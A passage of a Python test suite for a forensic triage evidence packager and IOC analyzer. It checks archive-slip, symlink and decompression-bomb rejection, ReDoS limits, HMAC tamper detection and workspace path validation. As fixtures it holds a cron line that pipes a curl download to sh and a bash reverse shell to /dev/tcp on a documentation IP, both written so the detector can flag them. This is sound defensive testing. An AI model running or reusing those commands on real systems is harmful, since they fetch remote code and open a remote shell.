        zf.writestr(zi, "/etc/passwd")
    with pytest.raises(ValueError, match="symlink"):
        pack_triage_evidence(plan=plan, artifacts_source=zip_sym, output_dir=tmp_path / "o2")

    zip_bomb = tmp_path / "zip_bomb.zip"
    with zipfile.ZipFile(zip_bomb, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("linux_auth.log", b"\x00" * (2 * 1024 * 1024))
    with pytest.raises(ValueError, match="decompression ratio|bomb"):
        pack_triage_evidence(plan=plan, artifacts_source=zip_bomb, output_dir=tmp_path / "o3")

    tar_slip = tmp_path / "tar_slip.tar.gz"
    with tarfile.open(tar_slip, "w:gz") as tf:
        ti = tarfile.TarInfo(name="../escape.txt")
        data = b"pwned"
        ti.size = len(data)
        tf.addfile(ti, io.BytesIO(data))
    with pytest.raises(ValueError, match="traversal|escape"):
        pack_triage_evidence(plan=plan, artifacts_source=tar_slip, output_dir=tmp_path / "o4")

    tar_sym = tmp_path / "tar_sym.tar.gz"
    with tarfile.open(tar_sym, "w:gz") as tf:
        ti = tarfile.TarInfo(name="linux_auth.log")
        ti.type = tarfile.SYMTYPE
        ti.linkname = "/etc/passwd"
        tf.addfile(ti)
    with pytest.raises(ValueError, match="symlink"):
        pack_triage_evidence(plan=plan, artifacts_source=tar_sym, output_dir=tmp_path / "o5")

    tar_bomb = tmp_path / "tar_bomb.tar.gz"
    with tarfile.open(tar_bomb, "w:gz") as tf:
        payload = b"A" * (2 * 1024 * 1024)
        ti = tarfile.TarInfo(name="linux_auth.log")
        ti.size = len(payload)
        tf.addfile(ti, io.BytesIO(payload))
    with pytest.raises(ValueError, match="decompression ratio|bomb"):
        pack_triage_evidence(plan=plan, artifacts_source=tar_bomb, output_dir=tmp_path / "o6")


def test_adversarial_redos_long_line_bounding_and_hit_cap() -> None:
    pb = load_builtin_playbooks()["linux_service_container_privesc"]
    huge_line = "curl " + ("a" * 250_000) + "\n"
    many_hits = ("* * * * * root curl http://198.51.100.1/x.sh | sh\n") * 120
    t0 = time.monotonic()
    res = analyze_target_artifacts(
        playbook=pb,
        artifact_payloads={
            "linux_processes.json": {"sha256": _sha256_bytes(b"[]"), "size_bytes": 2, "bytes": b"[]"},
            "linux_sockets.txt": {"sha256": _sha256_bytes(b""), "size_bytes": 0, "bytes": b""},
            "linux_container_metadata.txt": {"sha256": _sha256_bytes(b""), "size_bytes": 0, "bytes": b""},
            "linux_auth.log": {
                "sha256": _sha256_bytes(huge_line.encode()),
                "size_bytes": len(huge_line),
                "bytes": huge_line.encode(),
            },
            "linux_persistence.txt": {
                "sha256": _sha256_bytes(many_hits.encode()),
                "size_bytes": len(many_hits),
                "bytes": many_hits.encode(),
            },
        },
        asset_id="lin-redos",
    )
    elapsed = time.monotonic() - t0
    assert elapsed < 1.0, f"IOC analyzer took too long on 250 KiB line: {elapsed:.2f}s"
    assert res["verdict"] == VERDICT_SUSPICIOUS
    assert res["ioc_hit_count"] == MAX_HITS_PER_RULE


def test_adversarial_transit_tamper_and_post_seal_hmac_verification(tmp_path: Path) -> None:
    db = _create_test_db(
        tmp_path,
        run_id="run_tamper",
        assets=[{"asset_id": "lin-t", "os": "Ubuntu 24.04"}],
        findings=[{"finding_id": "f-1", "asset_id": "lin-t", "primary_cve": "CVE-2024-21626"}],
    )
    try:
        plan = build_triage_plan(db, run_id="run_tamper")
    finally:
        db.close()

    art_dir = tmp_path / "tampered_transit"
    art_dir.mkdir()
    clean_files = {
        "linux_processes.json": b'[{"pid":1,"ppid":0,"name":"systemd"}]',
        "linux_sockets.txt": b"tcp 0 0 0.0.0.0:443 LISTEN\n",
        "linux_container_metadata.txt": b"0::/init.scope\n",
        "linux_auth.log": b"Accepted publickey for ops\n",
        "linux_persistence.txt": b"# clean\n",
    }
    manifest_arts = []
    for fn, raw in clean_files.items():
        (art_dir / fn).write_bytes(raw)
        manifest_arts.append({"filename": fn, "sha256": _sha256_bytes(raw), "status": "collected"})
    (art_dir / "collection_manifest.json").write_text(
        json.dumps({"schema_version": "CollectionManifest@1.0", "artifacts": manifest_arts}),
        encoding="utf-8",
    )
    (art_dir / "linux_auth.log").write_bytes(b"Accepted publickey for ops (modified in transit)\n")

    signing_material = "test-triage-bundle-hmac-verification-key"
    bundle_dir = tmp_path / "bundle_tamper"
    manifest = pack_triage_evidence(
        plan=plan,
        artifacts_source=art_dir,
        output_dir=bundle_dir,
        hmac_key=signing_material,
    )
    validate_triage_evidence_manifest_schema(manifest)
    assert manifest["analysis"]["verdict"] == VERDICT_SUSPICIOUS
    assert len(manifest["analysis"]["tamper_anomalies"]) == 1
    assert manifest["analysis"]["tamper_anomalies"][0]["anomaly_type"] == "transit_hash_mismatch"

    ok = verify_triage_evidence_bundle(bundle_dir, hmac_key=signing_material, require_hmac=True)
    assert ok["verified"] is True and ok["hmac_verified"] is True

    bad_mac = verify_triage_evidence_bundle(bundle_dir, hmac_key="wrong-key", require_hmac=True)
    assert bad_mac["verified"] is False and bad_mac["integrity_ok"] is False

    missing_mac = verify_triage_evidence_bundle(bundle_dir, require_hmac=True)
    assert missing_mac["verified"] is False and missing_mac["integrity_ok"] is False

    extra = bundle_dir / "rogue.txt"
    extra.write_text("unsealed", encoding="utf-8")
    v_extra = verify_triage_evidence_bundle(bundle_dir, hmac_key=signing_material, require_hmac=True)
    assert v_extra["verified"] is False and v_extra["integrity_ok"] is False
    extra.unlink()

    rep = bundle_dir / "TRIAGE_REPORT.md"
    orig_rep = rep.read_bytes()
    rep.write_bytes(orig_rep + b"!")
    v_flip = verify_triage_evidence_bundle(bundle_dir, hmac_key=signing_material, require_hmac=True)
    assert v_flip["verified"] is False and v_flip["integrity_ok"] is False
    rep.write_bytes(orig_rep)

    sums = bundle_dir / "SHA256SUMS"
    orig_sums = sums.read_text(encoding="utf-8")
    sums.write_text(orig_sums.replace("a", "b", 1), encoding="utf-8")
    v_sums = verify_triage_evidence_bundle(bundle_dir, hmac_key=signing_material, require_hmac=True)
    assert v_sums["verified"] is False and v_sums["integrity_ok"] is False

    # Deleting SHA256SUMS and targeting triage_evidence_manifest.json directly MUST fail closed
    sums.unlink()
    v_missing_sums = verify_triage_evidence_bundle(
        bundle_dir / "triage_evidence_manifest.json",
        hmac_key=signing_material,
        require_hmac=False,
    )
    assert v_missing_sums["verified"] is False and v_missing_sums["integrity_ok"] is False


def test_adversarial_posix_collector_strips_raw_control_bytes_for_valid_json(tmp_path: Path) -> None:
    pb = load_builtin_playbooks()["linux_service_container_privesc"]
    sh_path = tmp_path / "collect.sh"
    sh_path.write_text(
        compile_linux_posix_collector(
            triage_id="trg_v1_0123456789abcdef",
            safe_asset_slug="ctrl-host",
            playbook=pb,
            min_free_mb=1,
            max_artifact_mb=4,
            max_bundle_mb=16,
        ),
        encoding="utf-8",
    )
    fake_root = tmp_path / "ctrl_root"
    _make_clean_linux_root(fake_root)
    (fake_root / "proc" / "4242").mkdir(parents=True)
    (fake_root / "proc" / "4242" / "comm").write_text("sh\n", encoding="utf-8")
    (fake_root / "proc" / "4242" / "status").write_text("PPid:\t200\n", encoding="utf-8")
    # Inject raw C0 control bytes (BEL \x07, ESC \x1b, BS \x08) into cmdline
    (fake_root / "proc" / "4242" / "cmdline").write_bytes(b"/bin/sh\x00-c\x00\x07\x08\x1b[31mid\x1b[0m\x00")

    ws = tmp_path / "ws_ctrl"
    res = subprocess.run(
        [
            "/bin/sh",
            str(sh_path),
            "--workspace-dir",
            str(ws),
            "--min-free-mb",
            "1",
            "--root-prefix",
            str(fake_root),
        ],
        capture_output=True,
        text=True,
        check=False,
    )
    assert res.returncode == 0, f"Collector failed: {res.stderr}"
    parsed = json.loads((ws / "linux_processes.json").read_text(encoding="utf-8"))
    assert any(p["pid"] == 4242 and p["name"] == "sh" for p in parsed)
    analysis = analyze_target_artifacts(
        playbook=pb,
        artifact_payloads={
            "linux_processes.json": {
                "sha256": _sha256_bytes((ws / "linux_processes.json").read_bytes()),
                "size_bytes": (ws / "linux_processes.json").stat().st_size,
                "bytes": (ws / "linux_processes.json").read_bytes(),
            }
        },
        asset_id="ctrl-host",
    )
    assert analysis["verdict"] == VERDICT_SUSPICIOUS
    assert any(h["rule_id"] == "lin_service_shell_spawn" for h in analysis["ioc_hits"])


def test_adversarial_handoff_file_fallback_disabled_rejects_disk_files(tmp_path: Path) -> None:
    """R5-AUD-03: allow_handoff_file_fallback=False strictly rejects filesystem paths."""
    db = _create_test_db(
        tmp_path,
        run_id="run_hf_guard",
        assets=[{"asset_id": "lin-hf", "os": "Ubuntu 24.04"}],
        findings=[{"finding_id": "f-hf-1", "asset_id": "lin-hf", "primary_cve": "CVE-2024-21626"}],
    )
    body: Dict[str, Any] = {
        "schema_version": "RemediationHandoff@1.0",
        "created_at_utc": "2026-06-01T00:00:00Z",
        "vpp_version": "2.2.0",
        "run_id": "run_hf_guard",
        "manifest_digest": None,
        "profile": "bod-26-04",
        "content_trust": "untrusted_scanner_fields_sanitized",
        "sanitization_audit": {
            "stripped_ansi_sequences": 0,
            "stripped_bidi_or_format_chars": 0,
            "stripped_control_chars": 0,
            "escaped_fences": 0,
            "truncated_fields": 0,
            "flagged_injection_markers": 0,
        },
        "selector": {
            "mode": "top_n",
            "action_ids": [],
            "goal": None,
            "top_n": 1,
            "target_risk_pct": None,
        },
        "actions": [
            {
                "action_id": "act-1",
                "rank": 1,
                "action_type": "upgrade_package",
                "target_key": "runc",
                "title": "Upgrade runc",
                "summary": "Upgrade runc runtime",
                "finding_ids": ["f-hf-1"],
                "asset_ids": ["lin-hf"],
                "cves": ["CVE-2024-21626"],
                "package_purls": [],
                "file_locations": [],
                "service_ports": [],
                "sla_bucket": "3-day + Forensic Triage",
                "kev_count": 1,
                "p1_count": 1,
                "p2_count": 0,
                "pre_kev_count": 0,
                "operational_risk_reduced": 9.5,
            }
        ],
        "projected_impact": {
            "actions_selected": 1,
            "findings_closed": 1,
            "assets_touched": 1,
            "kev_cleared": 1,
            "p1_cleared": 1,
            "pre_kev_cleared": 0,
            "risk_reduced": 9.5,
            "total_active_risk": 9.5,
            "risk_reduction_pct": 100.0,
        },
        "verification_contract": {
            "expected_closed_finding_ids": ["f-hf-1"],
            "touched_asset_ids": ["lin-hf"],
            "expected_risk_reduced": 9.5,
            "disallow_new_p1_or_kev_on_touched_assets": True,
        },
    }
    canon = json.dumps(body, sort_keys=True, separators=(",", ":"), ensure_ascii=True).encode("utf-8")
    sha = hashlib.sha256(canon).hexdigest()
    hof_id = f"hof_v1_{sha[:16]}"
    sealed_hof = {
        "schema_version": body["schema_version"],
        "handoff_id": hof_id,
        **{k: v for k, v in body.items() if k != "schema_version"},
        "integrity": {"canonical_alg": "sha256", "payload_sha256": sha},
    }
    hof_file = tmp_path / "valid_handoff.json"
    hof_file.write_text(json.dumps(sealed_hof), encoding="utf-8")

    try:
        # Must fail closed for string path, Path object, and non-DB handoff_id when fallback is disabled
        with pytest.raises(ValueError, match="file fallback is disabled|Invalid remediation handoff_id"):
            build_triage_plan(
                db,
                run_id="run_hf_guard",
                handoff_id_or_payload=str(hof_file),
                allow_handoff_file_fallback=False,
            )
        with pytest.raises(ValueError, match="allow_handoff_file_fallback=False"):
            build_triage_plan(
                db,
                run_id="run_hf_guard",
                handoff_id_or_payload=hof_file,
                allow_handoff_file_fallback=False,
            )
        with pytest.raises(ValueError, match="not found in workspace run"):
            build_triage_plan(
                db,
                run_id="run_hf_guard",
                handoff_id_or_payload=hof_id,
                allow_handoff_file_fallback=False,
            )

        # Explicitly allowing file fallback succeeds cleanly
        plan_ok = build_triage_plan(
            db,
            run_id="run_hf_guard",
            handoff_id_or_payload=str(hof_file),
            allow_handoff_file_fallback=True,
        )
        assert plan_ok["handoff_id"] == hof_id
        assert [t["asset_id"] for t in plan_ok["targets"]] == ["lin-hf"]
    finally:
        db.close()


def test_adversarial_posix_subdir_prefixes_clobber_caps_and_ps1_int64_streaming(tmp_path: Path) -> None:
    """R5-AUD-04: POSIX subdir blocking, symlink/clobber guard, pre-cap head -c, and PS1 Int64 streaming."""
    # Allowed /var/tmp and /tmp subdirs still validate cleanly
    assert validate_collection_workspace("/var/tmp/vpp_triage_safe", platform="linux") == "/var/tmp/vpp_triage_safe"
    assert validate_collection_workspace("/tmp/vpp_triage_safe", platform="linux") == "/tmp/vpp_triage_safe"

    pb_lin = load_builtin_playbooks()["linux_service_container_privesc"]
    sh_src = compile_linux_posix_collector(
        triage_id="trg_v1_0123456789abcdef",
        safe_asset_slug="node-sec",
        playbook=pb_lin,
        min_free_mb=1,
        max_artifact_mb=4,
        max_bundle_mb=16,
    )
    assert "mktemp -d" in sh_src
    assert 'head -c "$STAGE_CAP_BYTES"' in sh_src

    sh_path = tmp_path / "collect_sec.sh"
    sh_path.write_text(sh_src, encoding="utf-8")
    chk = subprocess.run(["/bin/sh", "-n", str(sh_path)], capture_output=True, text=True, check=False)
    assert chk.returncode == 0, f"sh -n failed: {chk.stderr}"

    # Reject protected OS subdirectories directly inside compiled .sh
    for bad_dir in ("/etc/cron.d/vpp", "/usr/local/bin/vpp", "/root/.ssh/vpp", "/var/log/vpp"):
        r_bad = subprocess.run(
            ["/bin/sh", str(sh_path), "--workspace-dir", bad_dir, "--min-free-mb", "1"],
            capture_output=True,
            text=True,
            check=False,
        )
        assert r_bad.returncode != 0, f"Compiled .sh failed to reject {bad_dir}"

    # Reject out-of-range integer cap (--max-artifact-mb 99999)
    r_cap = subprocess.run(
        [
            "/bin/sh",
            str(sh_path),
            "--workspace-dir",
            str(tmp_path / "ws_bad_cap"),
            "--max-artifact-mb",
            "99999",
        ],
        capture_output=True,
        text=True,
        check=False,
    )
    assert r_cap.returncode != 0
    assert not (tmp_path / "ws_bad_cap").exists()

    # Reject pre-existing workspace containing a planted symlink
    clobber_ws = tmp_path / "ws_planted"
    clobber_ws.mkdir()
    outside = tmp_path / "victim.txt"
    outside.write_text("untouched", encoding="utf-8")
    os.symlink(outside, clobber_ws / "linux_auth.log")
    fake_root = tmp_path / "r4_root"
    _make_clean_linux_root(fake_root)
    r_clob = subprocess.run(
        [
            "/bin/sh",
            str(sh_path),
            "--workspace-dir",
            str(clobber_ws),
            "--min-free-mb",
            "1",
            "--root-prefix",
            str(fake_root),
        ],
        capture_output=True,
        text=True,
        check=False,
    )
    assert r_clob.returncode != 0
    assert outside.read_text(encoding="utf-8") == "untouched"

    # PowerShell Int64 64 KiB streaming check (supports max_artifact_mb=2048 without Int32 byte[] allocation)
    pb_win = load_builtin_playbooks()["windows_iis_web_rce"]
    ps1_src = compile_windows_powershell_collector(
        triage_id="trg_v1_0123456789abcdef",
        safe_asset_slug="win-2048",
        playbook=pb_win,
        min_free_mb=1,
        max_artifact_mb=2048,
        max_bundle_mb=4096,
    )
    assert "New-Object byte[] $effectiveCap" not in ps1_src
    assert "System.IO.FileStream" in ps1_src
    assert "65536" in ps1_src
    assert "[int64]$effectiveCap" in ps1_src


def test_adversarial_verify_directory_member_and_byte_caps(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """R5-AUD-05: verify_triage_evidence_bundle enforces MAX_ARCHIVE_MEMBERS and MAX_EXTRACTED_BYTES on dirs."""
    db = _create_test_db(
        tmp_path,
        run_id="run_verify_caps",
        assets=[{"asset_id": "lin-cap", "os": "Ubuntu 24.04"}],
        findings=[{"finding_id": "f-1", "asset_id": "lin-cap", "primary_cve": "CVE-2024-21626"}],
    )
    try:
        plan = build_triage_plan(db, run_id="run_verify_caps")
    finally:
        db.close()

    art_dir = tmp_path / "arts_cap"
    art_dir.mkdir()
    (art_dir / "linux_processes.json").write_text("[]", encoding="utf-8")
    (art_dir / "linux_sockets.txt").write_text("tcp\n", encoding="utf-8")
    (art_dir / "linux_container_metadata.txt").write_text("0::/\n", encoding="utf-8")
    (art_dir / "linux_auth.log").write_text("ok\n" * 500, encoding="utf-8")
    (art_dir / "linux_persistence.txt").write_text("# clean\n", encoding="utf-8")

    bundle_dir = tmp_path / "bundle_cap"
    pack_triage_evidence(plan=plan, artifacts_source=art_dir, output_dir=bundle_dir)

    # Sanity check: passes under normal limits
    assert verify_triage_evidence_bundle(bundle_dir)["verified"] is True

    # Member cap breach fails closed with ValueError
    with monkeypatch.context() as mp:
        mp.setattr(triage_packager, "_MAX_SEALED_BUNDLE_FILES", 2)
        with pytest.raises(ValueError, match="exceeds maximum of 2 members"):
            verify_triage_evidence_bundle(bundle_dir)

    with monkeypatch.context() as mp:
        mp.setattr(triage_packager, "MAX_ARCHIVE_MEMBERS", 2)
        with pytest.raises(ValueError, match="exceeds maximum of 2 files"):
            pack_triage_evidence(
                plan=plan,
                artifacts_source=art_dir,
                output_dir=tmp_path / "bundle_cap_ingest",
            )

    # Cumulative byte cap breach fails closed with ValueError
    with monkeypatch.context() as mp:
        mp.setattr(triage_packager, "MAX_EXTRACTED_BYTES", 512)
        with pytest.raises(ValueError, match="cumulative bytes exceed"):
            verify_triage_evidence_bundle(bundle_dir)


def test_cross_component_bod_26_04_6scenario_drill_passes() -> None:
    from benchmarks.triage_drill.run_bod_26_04_drill import run_drill

    scorecard = run_drill()
    assert scorecard["all_passed"] is True
    assert scorecard["scenarios_total"] == 6
    assert scorecard["scenarios_passed"] == 6
    assert scorecard["total_elapsed_sec"] < 60.0


def test_adversarial_r5_aud_04_pass2_duplicate_slashes_and_windows_forward_slash(tmp_path: Path) -> None:
    """R5-AUD-04 Pass 2: reject POSIX duplicate slashes ('//') and Windows forward slashes ('/')."""
    # 1. Python validator rejects POSIX '//' and Windows '/'
    for bad_posix in ("//etc/cron.d/vpp", "/var//log/vpp", "/tmp//triage"):
        with pytest.raises(ValueError, match="duplicate slashes"):
            validate_collection_workspace(bad_posix, platform="linux")
    for bad_win in (r"C:\safe/../../Windows/System32", r"C:\Windows/System32", "C:/Triage/out"):
        with pytest.raises(ValueError, match="backslash"):
            validate_collection_workspace(bad_win, platform="windows")

    # 2. Compiled POSIX .sh live execution rejects '//etc/cron.d/vpp' and '/var//log/vpp'
    playbooks = load_builtin_playbooks()
    db_lin = _create_test_db(
        tmp_path / "lin_slash",
        run_id="run-slash",
        assets=[{"asset_id": "ast-lin", "hostname": "lin-01.example.com", "os": "Ubuntu 24.04 Linux"}],
        findings=[{"finding_id": "f-lin", "asset_id": "ast-lin", "primary_cve": "CVE-2024-21626"}],
    )
    try:
        plan = build_triage_plan(db_lin, run_id="run-slash", ml_mode="off")
    finally:
        db_lin.close()
    kit_dir = tmp_path / "kit_slash"
    written = write_triage_plan_kit(plan, kit_dir, playbooks=playbooks)
    sh_path = next(Path(p) for k, p in written.items() if k.endswith(".sh"))
    for hostile_ws in ("//etc/cron.d/vpp", "/var//log/vpp"):
        proc = subprocess.run(
            ["/bin/sh", str(sh_path), "--workspace-dir", hostile_ws],
            capture_output=True,
            text=True,
            check=False,
        )
        assert proc.returncode != 0
        assert "duplicate slashes" in (proc.stderr + proc.stdout).lower()

    # 3. Compiled PowerShell Assert-SafeWorkspacePath explicitly rejects forward slash '/'
    db_win = _create_test_db(
        tmp_path / "win_slash",
        run_id="run-slash-win",
        assets=[{"asset_id": "ast-win", "hostname": "iis-01.example.com", "os": "Windows Server 2022 IIS"}],
        findings=[{"finding_id": "f-win", "asset_id": "ast-win", "primary_cve": "CVE-2022-41082"}],
    )
    try:
        win_plan = build_triage_plan(db_win, run_id="run-slash-win", ml_mode="off")
    finally:
        db_win.close()
    win_kit = tmp_path / "kit_win_slash"
    win_written = write_triage_plan_kit(win_plan, win_kit, playbooks=playbooks)
    ps1_path = next(Path(p) for k, p in win_written.items() if k.endswith(".ps1"))
    ps1_text = ps1_path.read_text(encoding="utf-8")
    assert "$Candidate.Contains('/')" in ps1_text


def test_adversarial_fv02_truncated_linux_processes_json_fail_closed_and_prefix_ioc(
    tmp_path: Path,
) -> None:
    """FV-02: truncated linux_processes.json with trailing commas fails closed when clean and detects IOCs in prefix."""
    db = _create_test_db(
        tmp_path,
        run_id="run_fv02_trunc",
        assets=[{"asset_id": "lin-trunc", "hostname": "lin-trunc.corp", "os": "Ubuntu 24.04 Linux"}],
        findings=[{"finding_id": "f-1", "asset_id": "lin-trunc", "primary_cve": "CVE-2024-21626"}],
    )
    try:
        plan = build_triage_plan(db, run_id="run_fv02_trunc", ml_mode="off")
    finally:
        db.close()

    def _seed_clean_siblings(d: Path) -> None:
        d.mkdir(parents=True, exist_ok=True)
        (d / "linux_sockets.txt").write_text("tcp 0 0 0.0.0.0:443 LISTEN\n", encoding="utf-8")
        (d / "linux_container_metadata.txt").write_text("0::/init.scope\n", encoding="utf-8")
        (d / "linux_auth.log").write_text("Accepted publickey for ops\n", encoding="utf-8")
        (d / "linux_persistence.txt").write_text("# clean\n", encoding="utf-8")

    # (a) Truncated JSON array (trailing comma, missing closing ']') with clean prefix -> VERDICT_INCONCLUSIVE
    clean_trunc_json = (
        "[\n"
        '  {"pid":1,"ppid":0,"name":"systemd","cmdline":"/sbin/init","exe":"/sbin/init","deleted_exe":false},\n'
        '  {"pid":200,"ppid":1,"name":"nginx","cmdline":"nginx: worker","exe":"/usr/sbin/nginx","deleted_exe":false},\n'
        '  {"pid":201,"ppid":1,"name":"trun'
    )
    clean_dir = tmp_path / "arts_clean_trunc"
    _seed_clean_siblings(clean_dir)
    (clean_dir / "linux_processes.json").write_text(clean_trunc_json, encoding="utf-8")

    manifest_corrupt = pack_triage_evidence(
        plan=plan,
        artifacts_source=clean_dir,
        output_dir=tmp_path / "bundle_clean_trunc",
    )
    validate_triage_evidence_manifest_schema(manifest_corrupt)
    assert manifest_corrupt["analysis"]["verdict"] == VERDICT_INCONCLUSIVE
    assert manifest_corrupt["analysis"]["escalation_required"] is False
    corrupt_reasons = {
        m.get("filename"): m.get("reason")
        for m in manifest_corrupt["analysis"]["missing_required_artifacts"]
        if isinstance(m, dict)
    }
    assert corrupt_reasons.get("linux_processes.json") == "corrupt_json"

    # Also verify manifest-declared truncated=True fails closed to VERDICT_INCONCLUSIVE
    clean_dir_flagged = tmp_path / "arts_clean_trunc_manifest"
    _seed_clean_siblings(clean_dir_flagged)
    (clean_dir_flagged / "linux_processes.json").write_text(clean_trunc_json, encoding="utf-8")
    cm_rows = []
    for fname in (
        "linux_processes.json",
        "linux_sockets.txt",
        "linux_container_metadata.txt",
        "linux_auth.log",
        "linux_persistence.txt",
    ):
        raw = (clean_dir_flagged / fname).read_bytes()
        cm_rows.append(
            {
                "filename": fname,
                "sha256": _sha256_bytes(raw),
                "status": "collected",
                "truncated": fname == "linux_processes.json",
            }
        )
    (clean_dir_flagged / "collection_manifest.json").write_text(
        json.dumps({"schema_version": "CollectionManifest@1.0", "artifacts": cm_rows}),
        encoding="utf-8",
    )
    manifest_trunc = pack_triage_evidence(
        plan=plan,
        artifacts_source=clean_dir_flagged,
        output_dir=tmp_path / "bundle_clean_trunc_manifest",
    )
    validate_triage_evidence_manifest_schema(manifest_trunc)
    assert manifest_trunc["analysis"]["verdict"] == VERDICT_INCONCLUSIVE
    trunc_reasons = {
        m.get("filename"): m.get("reason")
        for m in manifest_trunc["analysis"]["missing_required_artifacts"]
        if isinstance(m, dict)
    }
    assert trunc_reasons.get("linux_processes.json") == "truncated"
    proc_art = next(a for a in manifest_trunc["artifacts"] if a["artifact_id"] == "linux_processes")
    assert proc_art["status"] == "truncated"

    # (b) Truncated JSON array (trailing comma) with malicious IOC in non-truncated prefix -> VERDICT_SUSPICIOUS
    ioc_trunc_json = (
        "[\n"
        '  {"pid":1,"ppid":0,"name":"systemd","cmdline":"/sbin/init","exe":"/sbin/init","deleted_exe":false},\n'
        '  {"pid":100,"ppid":1,"name":"containerd-shim","cmdline":"containerd-shim","exe":"/usr/bin/containerd-shim","deleted_exe":false},\n'
        '  {"pid":4242,"ppid":100,"name":"bash","cmdline":"bash -i >& /dev/tcp/198.51.100.99/4444 0>&1","exe":"/tmp/implant (deleted)","deleted_exe":true},\n'
        '  {"pid":4243,"ppid":100,"name":"trun'
    )
    ioc_dir = tmp_path / "arts_ioc_trunc"
    _seed_clean_siblings(ioc_dir)
    (ioc_dir / "linux_processes.json").write_text(ioc_trunc_json, encoding="utf-8")

    manifest_susp = pack_triage_evidence(
        plan=plan,
        artifacts_source=ioc_dir,
        output_dir=tmp_path / "bundle_ioc_trunc",
    )
    validate_triage_evidence_manifest_schema(manifest_susp)
    assert manifest_susp["analysis"]["verdict"] == VERDICT_SUSPICIOUS
    assert manifest_susp["analysis"]["escalation_required"] is True
    hit_rule_ids = {h["rule_id"] for h in manifest_susp["analysis"]["hits"]}
    assert "lin_service_shell_spawn" in hit_rule_ids
    assert "lin_deleted_exe_in_memory" in hit_rule_ids


def test_adversarial_fv02_windows_collector_status_error_fails_closed(tmp_path: Path) -> None:
    """FV-02: Windows collection_manifest.json status='error' with '[]' payload marks art_status='error' and VERDICT_INCONCLUSIVE."""
    db = _create_test_db(
        tmp_path,
        run_id="run_fv02_win_err",
        assets=[{"asset_id": "iis-err-01", "hostname": "iis-err-01.corp", "os": "Windows Server 2022"}],
        findings=[{"finding_id": "f-1", "asset_id": "iis-err-01", "primary_cve": "CVE-2021-34473"}],
    )
    try:
        plan = build_triage_plan(db, run_id="run_fv02_win_err", ml_mode="off")
    finally:
        db.close()

    art_dir = tmp_path / "win_err_arts"
    art_dir.mkdir()
    files = {
        "windows_processes.json": b"[]",
        "windows_net_connections.json": b"[]",
        "windows_iis_w3svc.log": b"#Fields: date time cs-uri-stem\n2026-06-01 00:00:00 /health\n",
        "windows_webroot_hashes.json": b"[]",
        "windows_persistence.json": b"{}",
        "windows_security_system_events.json": b"[]",
    }
    cm_artifacts = []
    for fname, raw in files.items():
        (art_dir / fname).write_bytes(raw)
        cm_artifacts.append(
            {
                "filename": fname,
                "sha256": _sha256_bytes(raw),
                "size_bytes": len(raw),
                "status": "error" if fname == "windows_processes.json" else "collected",
                "truncated": False,
            }
        )
    (art_dir / "collection_manifest.json").write_text(
        json.dumps({"schema_version": "CollectionManifest@1.0", "artifacts": cm_artifacts}),
        encoding="utf-8",
    )

    bundle_dir = tmp_path / "win_err_bundle"
    manifest = pack_triage_evidence(plan=plan, artifacts_source=art_dir, output_dir=bundle_dir)
    validate_triage_evidence_manifest_schema(manifest)
    assert manifest["analysis"]["verdict"] == VERDICT_INCONCLUSIVE
    assert manifest["analysis"]["escalation_required"] is False

    proc_art = next(a for a in manifest["artifacts"] if a["artifact_id"] == "windows_processes")
    assert proc_art["status"] == "error"
    err_reasons = {
        m.get("filename"): m.get("reason")
        for m in manifest["analysis"]["missing_required_artifacts"]
        if isinstance(m, dict)
    }
    assert err_reasons.get("windows_processes.json") == "collector_error"

    ver_ok = verify_triage_evidence_bundle(bundle_dir, fail_on="tamper")
    assert ver_ok["verified"] is True and ver_ok["integrity_ok"] is True
    ver_inc = verify_triage_evidence_bundle(bundle_dir, fail_on="inconclusive")
    assert ver_inc["verified"] is False and ver_inc["failure_reason"] == "inconclusive"


def test_adversarial_fv04a_multitarget_flat_dir_no_cross_asset_aliasing(tmp_path: Path) -> None:
    """FV-04a: 2-target Linux plan packed from flat artifacts_source must NOT alias files across targets."""
    db = _create_test_db(
        tmp_path,
        run_id="run_fv04a_flat",
        assets=[
            {"asset_id": "lin-node-01", "hostname": "lin-node-01.corp", "os": "Ubuntu 24.04 Linux"},
            {"asset_id": "lin-node-02", "hostname": "lin-node-02.corp", "os": "Ubuntu 24.04 Linux"},
        ],
        findings=[
            {"finding_id": "f-1", "asset_id": "lin-node-01", "primary_cve": "CVE-2024-21626"},
            {"finding_id": "f-2", "asset_id": "lin-node-02", "primary_cve": "CVE-2024-21626"},
        ],
    )
    try:
        plan = build_triage_plan(db, run_id="run_fv04a_flat", ml_mode="off")
    finally:
        db.close()
    assert len(plan["targets"]) == 2

    flat_dir = tmp_path / "flat_linux_arts"
    flat_dir.mkdir()
    (flat_dir / "linux_processes.json").write_text('[{"pid":1,"ppid":0,"name":"systemd"}]', encoding="utf-8")
    (flat_dir / "linux_sockets.txt").write_text("tcp 0 0 0.0.0.0:443 LISTEN\n", encoding="utf-8")
    (flat_dir / "linux_container_metadata.txt").write_text("0::/init.scope\n", encoding="utf-8")
    (flat_dir / "linux_auth.log").write_text("Accepted publickey for ops\n", encoding="utf-8")
    (flat_dir / "linux_persistence.txt").write_text("# clean\n", encoding="utf-8")

    manifest = pack_triage_evidence(
        plan=plan,
        artifacts_source=flat_dir,
        output_dir=tmp_path / "bundle_flat_multi",
    )
    validate_triage_evidence_manifest_schema(manifest)
    assert manifest["analysis"]["verdict"] == VERDICT_INCONCLUSIVE
    assert manifest["analysis"]["escalation_required"] is False
    missing_assets = {
        m.get("asset_id")
        for m in manifest["analysis"]["missing_required_artifacts"]
        if isinstance(m, dict)
    }
    assert missing_assets == {"lin-node-01", "lin-node-02"}
    assert all(a["status"] == "missing" for a in manifest["artifacts"])


def test_adversarial_verify_returns_verified_plan_for_dir_and_targz(tmp_path: Path) -> None:
    """verify_triage_evidence_bundle exposes strictly parsed sealed 'plan' dict for dir and .tar.gz bundles."""
    db = _create_test_db(
        tmp_path,
        run_id="run_plan_verify",
        assets=[{"asset_id": "lin-plan-ver", "hostname": "lin-plan-ver.corp", "os": "Ubuntu 24.04 Linux"}],
        findings=[{"finding_id": "f-1", "asset_id": "lin-plan-ver", "primary_cve": "CVE-2024-21626"}],
    )
    try:
        plan = build_triage_plan(db, run_id="run_plan_verify", ml_mode="off")
    finally:
        db.close()

    art_dir = tmp_path / "arts_plan_ver"
    art_dir.mkdir()
    (art_dir / "linux_processes.json").write_text('[{"pid":1,"ppid":0,"name":"systemd"}]', encoding="utf-8")
    (art_dir / "linux_sockets.txt").write_text("tcp 0 0 0.0.0.0:443 LISTEN\n", encoding="utf-8")
